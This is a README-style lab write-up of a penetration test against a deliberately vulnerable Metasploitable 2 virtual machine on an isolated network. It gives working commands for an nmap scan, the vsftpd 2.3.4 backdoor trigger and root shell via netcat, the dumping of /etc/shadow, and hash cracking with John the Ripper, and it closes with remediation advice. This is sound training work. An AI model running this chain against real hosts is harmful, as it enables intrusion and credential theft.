# metasploitable-walkthrough
A hands-on cybersecurity lab I built to learn penetration testing. A full attack chain against Metasploitable using Kali Linux, nmap, Metasploit, and John the Ripper.

## Overview
A full attack chain against Metasploitable 2, from reconnaissance to root access and password cracking:

1. **Reconnaissance** - discover open ports and services
2. **Exploitation** - abuse a vulnerable service to get a shell
3. **Post-exploitation** - extract credentials as root
4. **Password cracking** - recover plaintext passwords from hashes

## Lab Setup

| Component | Details |
|-----------|---------|
| Hypervisor | Oracle VirtualBox 7.2 |
| Attacker | Kali Linux — 192.168.190.3 |
| Target | Metasploitable 2 — 192.168.190.4 |
| Network | VirtualBox Host-Only (isolated) |

## Step 1 - Reconnaissance (nmap)

```bash
nmap -sV 192.168.190.4
```
![nmap scan](Metasploitable%20lab%20walkthrough%20screenshots/01-nmap.png)

The scan revealed **vsftpd 2.3.4** on port 21 — a version known to ship with a backdoor (CVE-2011-2523).

## Step 2 — Exploitation (vsftpd 2.3.4 backdoor)

A username ending in `:)` makes the server open a root shell on port 6200.

```bash
nc 192.168.190.4 21
USER hacker:)
PASS go
```

![backdoor trigger](Metasploitable%20lab%20walkthrough%20screenshots/02-backdoor.png)

Then connect to the backdoor shell on port 6200:

```bash
nc 192.168.190.4 6200
id
```

![root shell](Metasploitable%20lab%20walkthrough%20screenshots/03-root-shell.png)

**Result:** `uid=0(root)` — full root access.

## Step 3 — Post-Exploitation (looting credentials)

With root access, I dumped the account and password-hash files:

```bash
cat /etc/passwd
```

![etc passwd](Metasploitable%20lab%20walkthrough%20screenshots/04-passwd.png)

```bash
cat /etc/shadow
```

![etc shadow](Metasploitable%20lab%20walkthrough%20screenshots/05-shadow.png)

Reading `/etc/shadow` is only possible because the backdoor gave me root.

## Step 4 — Password Cracking (John the Ripper)

I combined the two files and cracked them with John:

```bash
unshadow passwd.txt shadow.txt > hashes.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --single hashes.txt
john --show hashes.txt
```

![cracked passwords](Metasploitable%20lab%20walkthrough%20screenshots/06-cracked.png)

### Results — 6 of 7 cracked

| Account | Password | Method |
|---------|----------|--------|
| msfadmin | msfadmin | single mode |
| user | user | single mode |
| postgres | postgres | single mode |
| service | service | wordlist |
| sys | batman | wordlist |
| klog | 123456789 | wordlist |
| root | *(not cracked)* | resisted both |

The `root` account used a password strong enough to survive both a common wordlist and single mode — a reminder that password strength matters even on an insecure host.

## What This Demonstrates

- Outdated services are a direct path to full system compromise.
- A single backdoored service (vsftpd) gave instant root with no credentials.
- Once root is obtained, all stored credentials are exposed.
- Weak and reused passwords fall instantly to automated cracking.

## Remediation

| Issue | Fix |
|-------|-----|
| Outdated vsftpd backdoor | Patch software; install only from trusted repos |
| Unnecessary open services | Disable or firewall off unused services |
| Weak/reused passwords | Enforce a strong password policy |
| No network segmentation | Isolate sensitive hosts with a firewall |

## Tools Used

nmap · netcat · John the Ripper · rockyou.txt · VirtualBox

## References

- [Metasploitable 2 (Rapid7)](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [CVE-2011-2523 — vsftpd 2.3.4 backdoor](https://nvd.nist.gov/vuln/detail/CVE-2011-2523)

![nmap scan]
